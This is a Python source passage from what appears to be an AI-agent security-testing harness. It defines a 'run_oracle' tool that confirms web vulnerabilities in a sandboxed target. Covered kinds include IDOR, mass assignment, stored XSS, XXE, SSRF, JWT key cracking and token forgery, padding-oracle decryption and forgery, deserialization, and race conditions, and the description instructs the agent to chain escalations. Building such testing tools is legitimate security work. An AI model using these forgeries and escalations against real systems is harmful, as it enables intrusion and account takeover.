            ctrl = str(args.get("control_path", ""))
            if not other or not ctrl:
                raise ValueError("cross_identity_read needs other_identity and control_path (the same route with an id that does not exist)")
            if other == who:
                raise ValueError("other_identity must be a different identity from identity - this oracle proves one account can read another "
                                  "account's object, so reading your own object back under the same identity confirms nothing")
            res = cross_identity_read(lambda: call(who, "GET", path, {}, ids), lambda: call(other, "GET", path, {}, ids),
                                      lambda: call(other, "GET", ctrl, {}, ids))
        elif kind == "cross_identity_write":
            field, value = str(args.get("field", "")), args.get("value")
            marker, read_path = str(args.get("marker", "")), str(args.get("read_path", "")) or path
            if not other:
                raise ValueError("cross_identity_write needs other_identity (the owner of the object the write targets)")
            if other == who:
                raise ValueError("other_identity must be a different identity from identity - this oracle proves a write made as one "
                                  "identity alters a record another identity owns, so writing to your own object under the same identity "
                                  "confirms nothing")
            if not field or value is None or not marker:
                raise ValueError("cross_identity_write needs field, value (the value the attacker writes to the owner's object) and marker "
                                  "(the literal text that would appear in the OWNER's own read-back ONLY if the attacker's write reached it)")
            extra, as_form = args.get("body") or {}, bool(args.get("form"))
            owner_read = lambda: call(other, "GET", read_path, {}, ids)  # noqa: E731
            res = cross_identity_write(owner_read, lambda: call(who, method, path, {**extra, field: value}, ids, as_form=as_form),
                                       owner_read, marker)
            if res.verdict == "confirmed":
                # the escalated account is `other` (the owner the write landed on), not `who` (the attacker who sent
                # it) - a seeded identity this harness can already log into, so switching to identity=other for a
                # later request is the chain, not a stolen credential to carry anywhere.
                res.artifact = {"escalated_identity": other, "field": field, "value": value}
        elif kind == "trusted_header_bypass":
            header_name, header_value = str(args.get("header", "")), str(args.get("header_value", ""))
            if not header_name or not header_value:
                raise ValueError("trusted_header_bypass needs header and header_value (the header name and value a hypothesis says the "
                                  "backend trusts instead of checking who is actually calling)")
            validate_header_name(header_name)
            res = trusted_header_bypass(lambda: call(who, method, path, {}, ids, {header_name: header_value}),
                                        lambda: call(who, method, path, {}, ids))
        elif kind == "host_header_poisoning":
            header_name = str(args.get("header", "X-Forwarded-Host"))
            validate_header_name(header_name)
            if header_name.lower() in ("host", "cookie"):
                raise ValueError(f"header {header_name!r} cannot be set: the sandbox transport always sends its own Host (the target "
                                  "is fixed) and the identity's own Cookie, so the oracle could never confirm through it. Use an "
                                  "override header such as X-Forwarded-Host, X-Host or X-Original-Host")
            res = host_header_poisoning(lambda host: call(who, method, path, {}, ids, {header_name: host}),
                                        lambda: call(who, method, path, {}, ids))
        elif kind == "mass_assignment":
            field, value, control_value = str(args.get("field", "")), args.get("value"), args.get("control_value")
            marker, read_path = str(args.get("marker", "")), str(args.get("read_path", "")) or path
            if not field or value is None or control_value is None or not marker:
                raise ValueError("mass_assignment needs field, value (the privileged value to try), control_value (an ordinary value for "
                                  "the same field), and marker (the literal text, e.g. the field and value exactly as this API renders "
                                  "them, that would appear in the read-back ONLY if the privileged value took effect)")
            extra, as_form = args.get("body") or {}, bool(args.get("form"))
            read_state = lambda: call(who, "GET", read_path, {}, ids)  # noqa: E731
            # `mass_assignment` itself only ever sees the READ-BACK (by design: a server that silently strips
            # the field still answers 2xx to the write itself, so the write's own status is not proof either
            # way) - but a write rejected outright (405/403/401, e.g. `method` defaulted to GET against a
            # POST-only route - measured live, 2026-11-28: a small model never set `method`, every write 405'd,
            # and "marker absent after write" read exactly like a silently-stripped field, no hint the method
            # itself was wrong) is a different failure than a field silently dropped by a 2xx write, so the
            # write's status is captured here, outside the pure oracle function, purely as a diagnostic note.
            write_statuses: list[int] = []

            def write_then_read(v):
                wr = call(who, method, path, {**extra, field: v}, ids, as_form=as_form)
                write_statuses.append(wr.status)
                return read_state()
            res = mass_assignment(read_state, lambda: write_then_read(value), lambda: write_then_read(control_value), marker)
            if res.verdict == "not_confirmed" and write_statuses and all(not (200 <= s < 300) for s in write_statuses):
                res.detail += (f" (every write attempt itself returned {sorted(set(write_statuses))}, not 2xx - this is not a silently "
                               f"stripped field, the write was rejected outright; check `method` {method!r} is the route's real write verb)")
            if res.verdict == "confirmed":
                # `who`'s OWN account now carries the privileged value (not a separate credential to copy around):
                # every later request sent as `who` already benefits from it, via the same persistent cookie jar
                # TargetHTTP already keeps per identity. Nothing to mint; the escalation IS the artifact.
                res.artifact = {"escalated_identity": who, "field": field, "value": value}
        elif kind == "stored_xss":
            read_path = str(args.get("read_path", ""))
            if not read_path or not param:
                raise ValueError("stored_xss needs param (the field the canary is stored into) and read_path (a request that reads back "
                                  "the page or field the stored value would render into)")
            # sib/sib_form (computed once above) supply any other fields the write needs and the form-encoding the
            # route expects - a review store that is form-encoded confirms even when the call omits form=true,
            # inferred from the agent's own earlier successful write to the same route (measured: vuln_shop V17).
            res = stored_xss(lambda payload: call(who, method, path, _pp(payload), ids, as_form=sib_form),
                             lambda: call(who, "GET", read_path, {}, ids))
        elif kind == "padding_oracle":
            cookie_name, cookie_value = str(args.get("cookie_name", "")), str(args.get("cookie_value", ""))
            if not cookie_name or not cookie_value:
                raise ValueError("padding_oracle needs cookie_name and cookie_value (the base64 IV+ciphertext value this cookie/token "
                                  "currently holds - read it from a previous response's Set-Cookie, or wherever the target issued it)")
            block_size = int(args.get("block_size") or 16)
            if block_size not in (8, 16):
                raise ValueError("block_size must be 8 (DES/3DES) or 16 (AES)")
            tries = max(8, min(int(args.get("tries") or 64), 128))
            body, as_form = args.get("body") or {}, bool(args.get("form"))
            full_decrypt = bool(args.get("full_decrypt"))
            forge_plaintext = args.get("forge_plaintext")
            max_oracle_requests = max(0, min(int(args.get("max_oracle_requests") or 4096), 20000))
            if forge_plaintext is not None and not isinstance(forge_plaintext, str):
                raise ValueError("padding_oracle's forge_plaintext must be a string (the plaintext to forge into a new, validly-encrypted value)")
            res = padding_oracle(lambda v: call(who, method, path, body, ids, as_form=as_form, cookie={cookie_name: v}), cookie_value, block_size, tries,
                                 full_decrypt=full_decrypt, forge_plaintext=forge_plaintext.encode() if forge_plaintext is not None else None,
                                 max_oracle_requests=max_oracle_requests)
        elif kind == "cookie_missing_secure_flag":
            cookie_name = str(args.get("cookie_name", ""))
            if not cookie_name:
                raise ValueError("cookie_missing_secure_flag needs cookie_name (the cookie a hypothesis says this request sets without "
                                  "the Secure attribute - read it off a previous response's Set-Cookie header)")
            body, as_form = args.get("body") or {}, bool(args.get("form"))
            res = cookie_missing_secure_flag(lambda: call(who, method, path, body, ids, as_form=as_form), cookie_name)
        elif kind == "sequential_idor":
            id_list = args.get("ids")
            if not isinstance(id_list, list) or len(id_list) < 2 or "{id}" not in path:
                raise ValueError("sequential_idor needs path containing '{id}' and ids (a list of at least two ids the hypothesis "
                                  "believes belong to other accounts)")
            res = sequential_idor(lambda rid: call(who, method, path.replace("{id}", str(rid)), {}, ids), id_list,
                                  anon_read=(None if who == "none" else
                                             lambda rid: call("none", method, path.replace("{id}", str(rid)), {}, ids)))
        else:
            raise ValueError(f"kind must be one of {list(KINDS)}")
        res.requests = ids
        http.oracle_results.append(res)
        return wrap_artifact("oracle " + kind, json.dumps(res.as_dict()))

    return Tool("run_oracle",
                "Ask CODE to confirm a hypothesis with a payload-and-control test it sends itself (each request is budgeted and gets an id to cite). "
                "method defaults to GET when you omit it - for a kind whose payload is a WRITE (mass_assignment, cross_identity_write, csrf_missing, "
                "missing_role_check, stored_xss's store side, race_condition), that is almost always wrong: set method to the route's real write verb "
                "(usually POST/PUT/PATCH) yourself. A write sent as GET against a write-only route typically answers 405, and the oracle's own "
                "not_confirmed detail then reads exactly like 'nothing happened' unless it says otherwise (measured live, 2026-11-28: every "
                "mass_assignment attempt 405'd because method was left at its GET default, and nothing in the result named the method as the problem "
                "until this note and mass_assignment's own detail-enrichment were added). "
                "kind: reflection (param is reflected unescaped), sql_boolean (param is injectable: TRUE/FALSE differential against base_value), "
                "boundary_value_accepted (param should enforce some unstated business rule - no negative quantity, a capped discount, a stock "
                "limit, anything: base_value is a normal in-range value, boundary_value is one that should violate the rule; confirmed only if "
                "boundary_value is accepted AND the real response changes differently from base_value's, meaning it was genuinely used, not "
                "clamped or rejected - domain-agnostic, like sql_boolean; needs path, param, boundary_value). "
                "cross_identity_read (identity owns the object at path, other_identity can read it too; control_path = same route, id that does not exist). ""cross_identity_write (identity writes to other_identity's object at path via field=value - the owner's id goes in path/body, not identity's own - "
                "marker is the literal text that would appear in other_identity's OWN read-back at read_path (default path) only if the write reached it; "
                "confirmed only if marker is absent before any write and present after, read as other_identity every time; proves an unauthorized WRITE, the "
                "write-side counterpart to cross_identity_read's unauthorized READ - needs path, other_identity, field, value, marker; a confirmed result's "
                "artifact.escalated_identity is other_identity itself - that seeded identity now carries the written value for every later request you send "
                "as it (TargetHTTP keeps its cookies, same as any identity), so if the escalation looks privileged, send a FOLLOW-UP http_request/run_oracle "
                "as that identity at a DIFFERENT, higher-value endpoint to show the real impact, then set that finding's chained_from to this oracle's "
                "request_ids). "
                "command_injection (param reaches a shell: an injected arithmetic expression is evaluated and its product comes back), "
                "path_traversal_known_file (for an app whose traversal never leaves its own tree - no OS file, no sensitive name plain path_traversal tries, reachable: "
                "target_path is a file you ALREADY know is real, found some other way, never the one this traversal is hypothesised to reach blind; marker is a literal "
                "snippet you already know its content holds; confirmed only if a traversal sequence toward target_path returns marker and a same-depth control naming a "
                "file that cannot exist does not; needs path, param, target_path, marker). "
                "xxe (param takes an XML document and a parser resolves external entities: /etc/passwd content comes back), xpath_injection (like sql_boolean, XPath conditions), "
                "ssrf (param takes a URL the server fetches: needs port, the target's own port; home_path = its front page), jwt_signature_not_verified (token = a JWT from a login response, "
                "path = an endpoint that needs it, header/scheme if not Authorization: Bearer, or cookie_name if the token lives in a cookie). jwt_weak_key_forgery (like jwt_signature_not_verified, but the key IS checked: "
                "cracks it against a short list of default/example keys and mints a token with claims changed, e.g. {\"sub\": \"admin\"}, to claim an identity never "
                "authenticated as; needs token, path, claims; a confirmed result's artifact.forged_token is the real forged JWT string - if this endpoint's own impact is "
                "unclear, send that exact token yourself via http_request's headers at a DIFFERENT, higher-value endpoint to show the real, connected impact, then set the "
                "resulting finding's chained_from to this oracle's request_ids instead of filing two disconnected findings). missing_role_check (a privileged, state-changing action - delete, promote, approve - with no role/ownership "
                "check: identity should NOT be authorized for it, path/method/body are the action itself, sent once; verify_path is a real request "
                "read afterwards that shows whether the action's effect is present, as verify_identity, default the same identity; verify_method "
                "defaults to GET but set it (with verify_body/verify_form) when the only observable effect needs a different request - e.g. "
                "POST /login to see whether a deleted user can still log in, when no GET exists to read the state back directly; needs path, "
                "method, verify_path). verify_path/verify_method is called up to 4 times (it is the read), so it must be side-effect-free or "
                "idempotent - a login attempt is fine, a second write is not: never point it at the same kind of action the oracle is testing. "
                "csrf_missing (a state-changing action by the identity it IS authorized for - path/method/body/form/verify_* all work the same as "
                "missing_role_check, identity is the legitimate one this time - sent once with its Origin/Referer forged to an unrelated site, like "
                "a cross-site <form> auto-submit; confirmed if the action still takes effect, meaning nothing ties the request to the site's own "
                "page; needs path, method, verify_path). "
                "race_condition (a limited-use action - redeem once, claim once - fired `parallel` times (default 10) AT ONCE from separate "
                "threads, since one-request-at-a-time can never land two in the same check-then-act window: path/method/body/form are the action, "
                "sent concurrently; control_body is the SAME kind of request but against a resource already known to be rejected (a used code, a "
                "depleted balance), sent once, alone, first - confirmed only if 2+ of the concurrent attempts come back unlike that rejection, i.e. "
                "more than one looks like it succeeded; needs path, method, control_body). "
                "insecure_deserialization (path/method takes a raw body that Python's pickle.loads might turn into live objects - only pickle is tested, not YAML or other formats: sends a harmless "
                "gadget object timed against a control gadget of the same shape; confirmed only by a consistent multi-second delay that proves code ran, never by touching "
                "the target's data; needs path, method; content_type if not application/octet-stream). "
                "yaml_deserialization (path/method takes a YAML document the server passes to yaml.load - the YAML counterpart of insecure_deserialization: "
                "sends a `!!python/object/apply:time.sleep` document timed against the same tag with argument 0; confirmed only by a consistent multi-second "
                "delay, never by touching data. Deliver it with file_field for a multipart upload (e.g. /yaml_hammer reads request.files['file'] - use "
                "file_field=\"file\"), or param for a body/query field, or neither for a raw body; needs path, method). "
                "sensitive_data_exposure (path/method returns a response; confirmed if it contains a full, unmasked, Luhn-valid payment-card number, or the "
                "exact `marker` literal you give for another known secret - a value that should never be in a body; re-read to require the SAME value twice. "
                "Use it on a record route like /get/<id> to show a PAN handed back in clear; needs path; param+value if a parameter selects the record; marker "
                "to look for a specific secret instead of a card; identity (or headers, e.g. a forged Authorization token) to reach a protected record). "
                "graphql_introspection (path is a GraphQL endpoint: the __schema query is sent as a real request, confirmed only if it returns real "
                "type/field names and a control naming a field that cannot exist errors; needs path). graphql_mutation_over_get (path is a GraphQL "
                "endpoint: sends a harmless mutation as a GET request instead of POST - confirmed if it executes, which is CSRF-class regardless of "
                "what the mutation does, since a GET can be triggered cross-site with no preflight; needs path). "
                "trusted_header_bypass (path/method should be gated, but a hypothesis says the backend trusts header/header_value instead of "
                "checking who is actually calling, e.g. X-Forwarded-For: 127.0.0.1 - confirmed only if the request is privileged WITH that header "
                "and denied (401/403) WITHOUT it; needs path, header, header_value). "
                "host_header_poisoning (path/method builds something - a password-reset link, a redirect - from a host-override header; mints its "
                "own attacker host and confirms it reflects back WITH the override (header, default X-Forwarded-Host) and not WITHOUT it; needs path, method). "
                "mass_assignment (identity writes to its own record at path via field=value, a privileged attribute it should not be able to set "
                "itself, read back from read_path (default path); control_value is an ordinary value for the SAME field, and marker is the literal "
                "text, e.g. the field and value exactly as this API renders them, that would show up ONLY if the privileged value took effect; "
                "confirmed only if marker is absent before any write and after the control write, but present after the privileged write; needs "
                "path, field, value, control_value, marker; body for other fields the write requires; a confirmed result's artifact.escalated_identity "
                "is identity itself, now carrying the privileged value for every later request sent as it - if that looks like a real privilege gain, "
                "send a FOLLOW-UP request as the SAME identity at a DIFFERENT, higher-value endpoint to show it, then set that finding's chained_from "
                "to this oracle's request_ids). "
                "stored_xss (param at path stores a value that read_path later renders back - a comment, a profile field; mints its own canary tag "
                "and confirms the raw, unescaped tag survives on read-back, not an HTML-escaped twin; needs path, param, read_path). "
                "sequential_idor (path contains a literal '{id}' placeholder; the SAME identity reads it once per id in ids - ids it should not own - "
                "confirmed only if at least two come back 2xx with genuinely distinct content, never by status codes alone; needs path with '{id}', ids "
                "(a JSON array of at least two id strings)). "
                "padding_oracle (cookie_name/cookie_value hold a value you believe is base64 of an IV plus AES-CBC ciphertext, e.g. a home-grown "
                "'encrypt a value into a cookie' scheme - tries single-byte tampers at one fixed position and checks whether the server's response "
                "reveals, directly or indirectly, whether that tamper left PKCS7 padding valid; confirmed only if tries split into both an "
                "answers-like-the-original class and an answers-differently class, each reproducible on a second try - this proves the plaintext can "
                "be recovered one byte at a time without the key (CWE-310), nothing else; needs path, cookie_name, cookie_value; block_size default 16, "
                "tries default 64 (bounded sampling, not a full search - may still miss a real oracle and answer not_confirmed). Costs up to ~70 requests. "
                "OPT-IN, only after it confirms, and only when you have deliberately raised the request budget for it: full_decrypt=true recovers the "
                "REAL plaintext of every block of cookie_value itself, in the result's artifact.decrypted; forge_plaintext='...' additionally mints a "
                "BRAND NEW valid ciphertext that decrypts to chosen text under the target's own key (no key ever touched), in artifact.forged_value, "
                "base64, ready to send as a new cookie/token value - e.g. forge a home-grown encrypted session into claiming a different role once you "
                "know its plaintext shape from a decrypt. Both cost up to ~128 requests PER BYTE PER BLOCK (256 in the worst case) against "
                "max_oracle_requests (default 4096, capped 20000) - spent from THIS SCAN's own request budget, not a separate pool: do not reach for "
                "either unless --max-requests was raised enough to afford it, and never as a default first move). "
                "cookie_missing_secure_flag (path/method is a request - a login, anything that starts a session - that a hypothesis says sets "
                "cookie_name without the Secure attribute; not a payload-and-differential check like the rest, a direct static read of the Set-Cookie "
                "header RFC 6265 already defines this attribute for: confirmed only if the cookie's own Set-Cookie entry is present but never carries "
                "Secure, every time the request is repeated; says nothing about HttpOnly or SameSite, only Secure, so it is never cited for a different "
                "CWE (CWE-614); needs path, cookie_name). "
                "A confirmed result makes a finding that cites its request_ids `exploited`; not_confirmed is not proof of safety. Costs from about 4 requests (most kinds) to a few hundred (path_traversal tries every depth and encoding; padding_oracle with full_decrypt up to max_oracle_requests; cookie_missing_secure_flag 4).",
                _schema(kind={"type": "string", "enum": list(KINDS)}, path={"type": "string"}, param={"type": "string", "optional": True},
                        method={"type": "string", "enum": ["GET", "POST", "PUT", "PATCH", "DELETE"], "optional": True}, base_value={"type": "string", "optional": True},
                        identity={"type": "string", "optional": True}, other_identity={"type": "string", "optional": True},
                        control_path={"type": "string", "optional": True}, port={"type": "string", "optional": True}, home_path={"type": "string", "optional": True},
                        token={"type": "string", "optional": True}, header={"type": "string", "optional": True}, scheme={"type": "string", "optional": True},
                        claims={"type": "object", "optional": True}, body={"type": "object", "optional": True}, form={"type": "boolean", "optional": True},
                        verify_path={"type": "string", "optional": True}, verify_identity={"type": "string", "optional": True},
                        verify_method={"type": "string", "enum": ["GET", "POST", "PUT", "PATCH", "DELETE"], "optional": True},
                        verify_body={"type": "object", "optional": True}, verify_form={"type": "boolean", "optional": True},
                        content_type={"type": "string", "optional": True}, control_body={"type": "object", "optional": True},
                        parallel={"type": "string", "optional": True}, boundary_value={"type": "string", "optional": True},
                        header_value={"type": "string", "optional": True}, read_path={"type": "string", "optional": True},
                        field={"type": "string", "optional": True}, value={"type": "string", "optional": True},
                        control_value={"type": "string", "optional": True}, marker={"type": "string", "optional": True},
                        ids={"type": "array", "items": {"type": "string"}, "optional": True},
                        cookie_name={"type": "string", "optional": True}, cookie_value={"type": "string", "optional": True},
                        block_size={"type": "string", "optional": True}, tries={"type": "string", "optional": True},
                        full_decrypt={"type": "boolean", "optional": True}, forge_plaintext={"type": "string", "optional": True},
                        max_oracle_requests={"type": "string", "optional": True},
                        file_field={"type": "string", "optional": True}, filename={"type": "string", "optional": True},
                        headers={"type": "object", "optional": True},
                        target_path={"type": "string", "optional": True}), handler)
